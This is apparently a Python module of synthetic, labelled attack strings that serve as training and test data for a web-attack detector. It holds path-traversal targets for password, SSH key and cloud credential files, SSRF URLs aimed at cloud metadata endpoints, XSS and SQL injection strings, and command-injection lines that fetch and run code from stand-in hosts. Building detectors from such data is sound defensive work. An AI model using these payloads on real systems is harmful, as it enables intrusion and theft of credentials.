# SPDX-License-Identifier: Apache-2.0
"""Extra path-traversal and SSRF payloads (M6c).

The first ten payloads of each category live in ``synthetic.py``. M10 missed SSRF hostnames and IP
spellings it had not seen (`metadata.google.internal` 6/33, a decimal IP 15/21 when buried in a
large request) and traversal prefixes with no target file, because it learned from five payloads
of each. These lists are appended to ``synthetic.PAYLOADS`` (so ``large.py`` uses them too); the
even/odd train/test split by index still applies, so a payload is never in both.

``NOVEL_*`` are different: payloads that are in *no* training pool, used only by the ``novel``
test file of ``merlon_train.focus`` to measure generalisation. Since m16 the training pools have
the same kinds of encoded dots and slashes (``TRAVERSAL_EVASIONS``), so ``novel`` traversal now
measures new strings, not new spellings (ADR 0037). All text is synthetic,
written from public attack documentation (OWASP, vendor metadata docs); no real traffic.
"""

from __future__ import annotations

# (payload, severity 1-5). Hosts are reserved or documentation names (`.test`, `.example`).
TRAVERSAL: list[tuple[str, int]] = [
    ("../../../../../../etc/passwd", 4),
    ("../../../etc/hosts", 3),
    ("../../../../etc/group", 3),
    ("/etc/passwd", 4),
    ("/etc/shadow%00", 4),
    ("../../../../proc/version", 3),
    ("/proc/self/cmdline", 3),
    ("../../../../proc/self/environ", 4),
    ("..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", 4),
    ("C:\\boot.ini", 3),
    ("..\\..\\..\\boot.ini", 3),
    ("c:\\windows\\win.ini", 3),
    ("../../../../wp-config.php", 5),
    ("../../.env", 5),
    ("../../../.env.production", 5),
    ("../../../../root/.ssh/id_rsa", 5),
    ("../../../home/app/.ssh/authorized_keys", 4),
    ("../../../../root/.bash_history", 4),
    ("../../../../home/user/.aws/credentials", 5),
    ("../../../var/www/html/config.php", 4),
    ("../../../../var/log/auth.log", 3),
    ("../../../../var/log/apache2/access.log", 3),
    ("../../config/secrets.yml", 4),
    ("../../application.properties", 4),
    ("../../../settings.py", 4),
    ("../../../../WEB-INF/web.xml", 4),
    ("..%2f..%2f..%2f..%2fetc%2fpasswd", 4),
    ("..%2F..%2F..%2Fetc%2Fshadow", 4),
    ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", 4),
    ("%2e%2e/%2e%2e/%2e%2e/etc/passwd", 4),
    ("..%252f..%252f..%252fetc%252fpasswd", 4),
    ("..%5c..%5c..%5cwindows%5cwin.ini", 4),
    ("..%255c..%255c..%255cwindows%255cwin.ini", 4),
    ("....//....//....//....//etc/passwd", 4),
    ("....\\\\....\\\\....\\\\windows\\\\win.ini", 4),
    ("..;/..;/..;/etc/passwd", 4),
    ("/..\\../..\\../etc/passwd", 4),
    ("../../../../etc/passwd%00.png", 4),
    ("../../../../etc/passwd\x00.jpg", 4),
    ("/static/../../../../etc/passwd", 4),
    ("/images/..%2f..%2f..%2fetc%2fpasswd", 4),
    ("/var/www/../../etc/passwd", 4),
    ("/usr/share/../../../etc/passwd", 4),
    ("file:///etc/hosts", 3),
    ("file:///c:/windows/win.ini", 3),
    ("file:///proc/self/environ", 4),
    ("php://filter/convert.base64-encode/resource=../config.php", 5),
    ("php://filter/read=string.rot13/resource=index.php", 4),
    ("expect://id", 5),
    ("zip://../../uploads/a.zip#shell.php", 4),
    ("../../../../../../../../../../../../etc/passwd", 4),
    ("../" * 12 + "etc/shadow", 4),
    ("..\\" * 10 + "windows\\system32\\config\\sam", 5),
    ("/././././../../../../etc/passwd", 4),
    ("%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5cwin.ini", 4),
    ("..%c1%9c..%c1%9c..%c1%9cwindows%c1%9cwin.ini", 4),
    ("../../../../etc/nginx/nginx.conf", 3),
    ("../../../../etc/mysql/my.cnf", 3),
    ("../../../../etc/apache2/apache2.conf", 3),
    ("../../../../etc/ssh/sshd_config", 3),
    ("../../../../etc/crontab", 3),
    ("../.git/HEAD", 3),
    ("../../.htpasswd", 4),
    ("../../../../docker-compose.yml", 3),
    ("../../../.dockerenv", 3),
    ("../../../../var/run/secrets/kubernetes.io/serviceaccount/token", 5),
]

SSRF: list[tuple[str, int]] = [
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", 5),
    ("http://169.254.169.254/latest/user-data", 4),
    ("http://169.254.169.254/latest/api/token", 4),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", 4),
    ("http://169.254.169.254/metadata/v1/", 4),
    ("http://169.254.169.254/openstack/latest/meta_data.json", 4),
    ("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token", 5),
    ("http://metadata/computeMetadata/v1/project/project-id", 4),
    ("http://metadata.google.internal/computeMetadata/v1/instance/hostname", 4),
    ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", 5),
    ("http://169.254.170.2/v2/credentials/", 5),
    ("http://localhost/", 3),
    ("http://localhost:8080/admin", 4),
    ("http://localhost:9200/_cat/indices", 4),
    ("http://localhost:5984/_all_dbs", 4),
    ("http://localhost:8500/v1/agent/self", 4),
    ("http://localhost:2375/containers/json", 5),
    ("http://127.0.0.1/server-status", 3),
    ("http://127.0.0.1:8080/actuator/env", 4),
    ("http://127.0.0.1:9000/", 3),
    ("http://127.0.0.1:3306/", 3),
    ("http://127.0.0.1:27017/", 3),
    ("http://127.0.0.1:11211/", 3),
    ("http://127.0.0.1:5000/internal/debug", 4),
    ("http://0.0.0.0:8080/", 3),
    ("http://0.0.0.0/", 3),
    ("http://[::1]:8080/", 3),
    ("http://[::]/", 3),
    ("http://127.1/", 3),
    ("http://0x7f.0x0.0x0.0x1/", 3),
    ("http://0177.0.0.1/", 3),
    ("http://017700000001/", 3),
    ("http://0x7f000001/admin", 3),
    ("http://2130706433/admin", 3),
    ("http://3232235777/", 3),
    ("http://10.0.0.1/", 3),
    ("http://10.0.0.5:8080/internal/health", 3),
    ("http://10.10.10.10/admin", 3),
    ("http://172.16.0.10/", 3),
    ("http://172.31.255.254:8443/", 3),
    ("http://192.168.0.1/", 3),
    ("http://192.168.1.1/admin", 3),
    ("http://192.168.100.50:8080/", 3),
    ("http://intranet/", 3),
    ("http://intranet.corp.example/wiki", 3),
    ("http://admin.internal/", 4),
    ("http://db.internal:5432/", 3),
    ("http://jenkins.internal:8080/script", 4),
    ("http://grafana.internal:3000/api/datasources", 4),
    ("http://vault.service.consul:8200/v1/sys/health", 4),
    ("http://kubernetes.default.svc/api/v1/secrets", 5),
    ("https://kubernetes.default.svc.cluster.local/api", 5),
    ("http://redis:6379/", 3),
    ("http://elasticsearch:9200/", 3),
    ("http://rabbitmq:15672/api/overview", 3),
    ("http://127.0.0.1.nip.io/", 3),
    ("http://169.254.169.254.nip.io/latest/meta-data/", 4),
    ("http://localtest.me/admin", 3),
    ("http://attacker.example@127.0.0.1/", 4),
    ("http://127.0.0.1#@allowed.example/", 4),
    ("http://allowed.example.attacker.test/", 2),
    ("http://abc123.oast.test/", 3),
    ("http://x1y2z3.interact.test/", 3),
    ("https://callback.attacker.test/ping?c=1", 2),
    ("gopher://127.0.0.1:25/_HELO%20x", 4),
    ("gopher://localhost:11211/_stats", 4),
    ("gopher://10.0.0.5:6379/_FLUSHALL", 5),
    ("dict://localhost:6379/info", 3),
    ("ldap://127.0.0.1:389/", 3),
    ("ldap://localhost:1389/Exploit", 4),
    ("sftp://127.0.0.1:22/", 3),
    ("tftp://10.0.0.1/config", 3),
    ("ftp://127.0.0.1/", 3),
    ("jar:http://127.0.0.1:8080/a.jar!/", 3),
    ("http://127.0.0.1:8080/", 3),
]

# Spellings and schemes in no training pool. Used only for the `novel` test file.
NOVEL_TRAVERSAL: list[tuple[str, int]] = [
    ("..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", 4),
    ("..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd", 4),
    ("%uff0e%uff0e%u2215%uff0e%uff0e%u2215etc%u2215passwd", 4),
    ("/..;/..;/manager/html", 4),
    ("/static../etc/passwd", 4),
    ("....\\/....\\/....\\/etc/passwd", 4),
    ("file%3a%2f%2f%2fetc%2fpasswd", 4),
    ("/proc/self/cwd/app.py", 4),
    ("\\\\?\\C:\\Windows\\win.ini", 3),
    ("/WEB-INF/classes/application.xml", 4),
    ("..%00/..%00/etc/passwd", 4),
    ("/etc/passwd%2500.jpg", 4),
    ("../../evil.sh", 3),
    ("/.%2e/.%2e/.%2e/etc/passwd", 4),
    ("data/../../../../etc/passwd", 4),
]

NOVEL_SSRF: list[tuple[str, int]] = [
    ("http://[::ffff:7f00:1]/", 3),
    ("http://[0:0:0:0:0:ffff:127.0.0.1]/admin", 3),
    ("http://0/", 3),
    ("http://100.100.100.200/latest/meta-data/", 4),
    ("http://192.0.0.192/latest/", 3),
    ("http://localhost.localdomain:8080/", 3),
    ("http://consul.service.consul:8500/v1/agent/self", 4),
    ("http://169.254.169.254:80/latest/meta-data/hostname", 4),
    ("netdoc:///etc/passwd", 3),
    ("http://user:pass@127.0.0.1:8080/", 3),
    ("http://127.0.0.1%2509.attacker.test/", 3),
    ("http://①②⑦.⓪.⓪.①/", 3),
    ("http://[fd00::1]/", 3),
    ("http://gateway.docker.internal:2375/version", 4),
    ("http://host.docker.internal:8080/", 3),
]


# m16 (ADR 0037): attack forms that no pool had, so the model learns to read them instead of
# relying on where a request is sent. Written from public filter-evasion documentation (OWASP's
# XSS and path-traversal cheat sheets, shell quoting rules), not copied from any test set.
# Appended to ``synthetic.PAYLOADS``; the even/odd split still applies.

# XSS: HTML5 event handlers, editable and draggable elements, nested and split tags.
XSS_MORE: list[tuple[str, int]] = [
    ('<div draggable="true" ondragstart="alert(1)">drag</div>', 3),
    ("<p contenteditable onbeforeinput=alert(1)>edit me</p>", 3),
    ("<video><source onerror=alert(1)></video>", 3),
    ("<audio src=x onerror=alert(document.domain)>", 3),
    ("<svg><animate onbegin=alert(1) attributeName=x dur=1s>", 3),
    ("<marquee onstart=alert(1)>news</marquee>", 3),
    ("<body onpageshow=alert(1)>", 3),
    ("<input onblur=alert(1) autofocus><input autofocus>", 3),
    ("<select onfocus=alert(1) autofocus>", 3),
    ("<textarea onfocusin=alert(1) autofocus>", 3),
    ("<div onpointerover=alert(1)>hover here</div>", 3),
    ('<div style="animation-name:spin" onanimationend=alert(1)></div>', 3),
    ("<form><button formaction=javascript:alert(1)>go</button></form>", 3),
    ('<object data="javascript:alert(1)">', 3),
    ("<embed src=javascript:alert(1)>", 3),
    ("<scr<script>ipt>alert(1)</scr</script>ipt>", 3),
    ("<<script>alert(1);//<</script>", 3),
    ("<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>", 3),
    ("<svg/onload=alert`1`>", 3),
    ('<a href="javascript&colon;alert(1)">open</a>', 3),
    ('<div onwheel=alert(1) style="height:900px">scroll</div>', 3),
    ("<details ontoggle=prompt(1) open>", 3),
    ("<body oncontextmenu=confirm(1)>", 3),
    ("<x onclick=alert(1)>click</x>", 3),
    ('<iframe srcdoc="<script>alert(1)</script>">', 4),
    ('" autofocus onfocus="alert(1)', 3),
    ("';alert(String.fromCharCode(88,83,83))//", 3),
    ("<span ondblclick=alert(1)>twice</span>", 3),
]

# Command injection: Windows command chains, and shell spellings without spaces or with a newline.
RCE_MORE: list[tuple[str, int]] = [
    ("& dir C:\\", 4),
    ("&& type C:\\Windows\\win.ini", 5),
    ("| type %SYSTEMROOT%\\win.ini", 5),
    ("|| net user", 5),
    ("& ipconfig /all", 4),
    ("& whoami /priv", 5),
    ("| tasklist", 4),
    ("&& systeminfo", 4),
    ('& powershell -nop -c "iex(iwr http://x.test/a)"', 5),
    ("| cmd /c set", 4),
    ("& certutil -urlcache -f http://x.test/a a.exe", 5),
    ("&& findstr /si password *.config", 5),
    (";cat$IFS/etc/passwd", 5),
    (";{cat,/etc/passwd}", 5),
    ("|curl${IFS}http://x.test/s|sh", 5),
    ("$(id)", 5),
    ("%0a/usr/bin/id", 4),
    (";sleep 5", 4),
    ("| nslookup x.test", 4),
    ("`uname -a`", 4),
]

# SQL injection: blind, time-based and comment-split forms.
SQLI_MORE: list[tuple[str, int]] = [
    ("1' AND 1=1--", 3),
    ("1' AND '1'='2", 3),
    ("1 OR 1=1", 3),
    ("'; WAITFOR DELAY '0:0:5'--", 4),
    ("1' AND SUBSTRING(@@version,1,1)='5", 4),
    ("1'/**/UNION/**/SELECT/**/1,2--", 5),
    ("admin' #", 3),
    ("' OR ''='", 3),
    ("1' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--", 4),
    ("-1' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--", 5),
    ("1'||(SELECT pg_sleep(5))--", 4),
    ("1' AND ASCII(SUBSTR((SELECT user()),1,1))>64--", 4),
    ("') UNION SELECT NULL--", 4),
    ("1 AND 1=CONVERT(int,@@version)", 4),
    ("1' RLIKE (SELECT 1)--", 4),
    ('" OR ""="', 3),
]


def _traversal_evasions() -> list[tuple[str, int]]:
    """Traversal spelled with encoded or look-alike dots and separators: percent and double
    encoding, overlong UTF-8, IIS ``%u`` escapes, Unicode slashes, invalid escapes, ``..;`` and
    ``....//``, at depths 3 to 8, aimed at Unix and Windows files. Deterministic."""
    import random

    dots = ["..", "%2e%2e", "%252e%252e", "%c0%ae%c0%ae", "%uff0e%uff0e", "0x2e0x2e", "....", "..;"]
    seps = [
        "/",
        "\\",
        "%2f",
        "%5c",
        "%252f",
        "%c0%af",
        "%e0%80%af",
        "%c1%9c",
        "%u2215",
        "\u2215",
        "\u2216",
        "%ef%bc%8f",
        "%zz",
        "%g0",
    ]
    targets = [
        ("etc{s}passwd", 4),
        ("etc{s}issue", 3),
        ("etc{s}hosts", 3),
        ("boot.ini", 4),
        ("windows{s}win.ini", 4),
        ("windows{s}system32{s}drivers{s}etc{s}hosts", 4),
        ("proc{s}self{s}environ", 4),
        ("WEB-INF{s}web.xml", 4),
    ]
    rng = random.Random("m16-traversal-evasions")  # noqa: S311 (not security)
    out: list[tuple[str, int]] = []
    seen = {p for p, _ in NOVEL_TRAVERSAL}
    while len(out) < 96:
        dot, sep, (target, sev) = rng.choice(dots), rng.choice(seps), rng.choice(targets)
        if dot == "...." and sep not in ("/", "\\"):
            continue
        step = dot + (sep * 2 if dot == "...." else sep)
        payload = step * rng.randint(3, 8) + target.format(s=sep)
        if payload not in seen and payload not in {p for p, _ in out}:
            out.append((payload, sev))
    return out


TRAVERSAL_EVASIONS = _traversal_evasions()
